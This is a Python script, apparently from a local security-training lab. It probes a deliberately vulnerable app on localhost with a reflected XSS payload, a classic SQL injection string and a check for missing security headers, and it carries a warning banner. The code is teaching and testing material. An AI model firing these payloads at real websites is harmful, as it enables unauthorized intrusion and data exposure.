#!/usr/bin/env python3
"""
Quick Start - Ejecuta un ataque XSS de demostración rápida
"""

import requests
import sys
from urllib.parse import urlencode

# Colores
GREEN = '\033[92m'
RED = '\033[91m'
YELLOW = '\033[93m'
BLUE = '\033[94m'
BOLD = '\033[1m'
END = '\033[0m'

def test_xss_quick():
    """Prueba XSS rápida"""
    target = "http://localhost:5000/vulnerable/xss-vulnerable"
    payload = "<script>alert('XSS EXPLOITED!')</script>"
    
    print(f"{BOLD}{BLUE}=== XSS QUICK TEST ==={END}\n")
    print(f"Target: {target}")
    print(f"Payload: {payload}\n")
    
    try:
        url = f"{target}?q={payload}"
        response = requests.get(url, verify=False, timeout=5)
        
        if payload in response.text:
            print(f"{GREEN}✓ XSS VULNERABLE!{END}")
            print(f"{YELLOW}El payload aparece sin sanitizar en la respuesta{END}")
            print(f"\n{BLUE}URL de prueba:{END}")
            print(f"{url}\n")
            print(f"{YELLOW}Abre esa URL en tu navegador para ver el alert.{END}")
            return True
        else:
            print(f"{RED}✗ No vulnerable o protegido{END}")
            return False
    except Exception as e:
        print(f"{RED}✗ Error: {str(e)}{END}")
        return False


def test_sqli_quick():
    """Prueba SQL Injection rápida"""
    target = "http://localhost:5000/vulnerable/user-profile"
    payload = "1' OR '1'='1"
    
    print(f"{BOLD}{BLUE}=== SQL INJECTION QUICK TEST ==={END}\n")
    print(f"Target: {target}")
    print(f"Payload: id={payload}\n")
    
    try:
        response = requests.get(f"{target}?id={payload}", verify=False, timeout=5)
        
        if 'Injected' in response.text or 'Hacker' in response.text:
            print(f"{GREEN}✓ SQL INJECTION VULNERABLE!{END}")
            print(f"{YELLOW}La aplicación muestra datos inesperados{END}")
            print(f"\n{BLUE}URL de prueba:{END}")
            print(f"{target}?id={payload}\n")
            return True
        else:
            print(f"{RED}✗ No vulnerable{END}")
            return False
    except Exception as e:
        print(f"{RED}✗ Error: {str(e)}{END}")
        return False


def test_headers_quick():
    """Escaneo rápido de headers"""
    target = "http://localhost:5000/vulnerable/missing-headers"
    
    print(f"{BOLD}{BLUE}=== HEADER SECURITY QUICK TEST ==={END}\n")
    print(f"Target: {target}\n")
    
    critical_headers = [
        'Strict-Transport-Security',
        'X-Content-Type-Options',
        'X-Frame-Options',
        'Content-Security-Policy'
    ]
    
    try:
        response = requests.head(target, verify=False, timeout=5)
        headers = response.headers
        
        missing = 0
        for header in critical_headers:
            if header in headers:
                print(f"{GREEN}✓ {header}{END}")
            else:
                print(f"{RED}✗ FALTANTE: {header}{END}")
                missing += 1
        
        print(f"\n{YELLOW}Headers faltantes: {missing}/{len(critical_headers)}{END}")
        return missing > 0
    except Exception as e:
        print(f"{RED}✗ Error: {str(e)}{END}")
        return False


def main():
    print(f"{BOLD}{RED}")
    print("""
    ╔════════════════════════════════════════════════════╗
    ║         QUICK ATTACK TESTER - LOCALHOST ONLY       ║
    ║                                                    ║
    ║ ⚠️  Only for authorized testing environments      ║
    ║ ⚠️  NOT for real websites without permission      ║
    ╚════════════════════════════════════════════════════╝
    """)
    print(f"{END}\n")
    
    attack = sys.argv[1] if len(sys.argv) > 1 else ""
    
    if attack.lower() == "xss":
        test_xss_quick()
    elif attack.lower() == "sqli":
        test_sqli_quick()
    elif attack.lower() == "headers":
        test_headers_quick()
    else:
        print(f"{BOLD}Uso:{END}")
        print(f"  python quick_attack.py xss      # Test XSS")
        print(f"  python quick_attack.py sqli     # Test SQL Injection")
        print(f"  python quick_attack.py headers  # Test Headers\n")
        
        print(f"{BOLD}Ejecutando todos...{END}\n")
        test_xss_quick()
        print()
        test_sqli_quick()
        print()
        test_headers_quick()


if __name__ == '__main__':
    main()
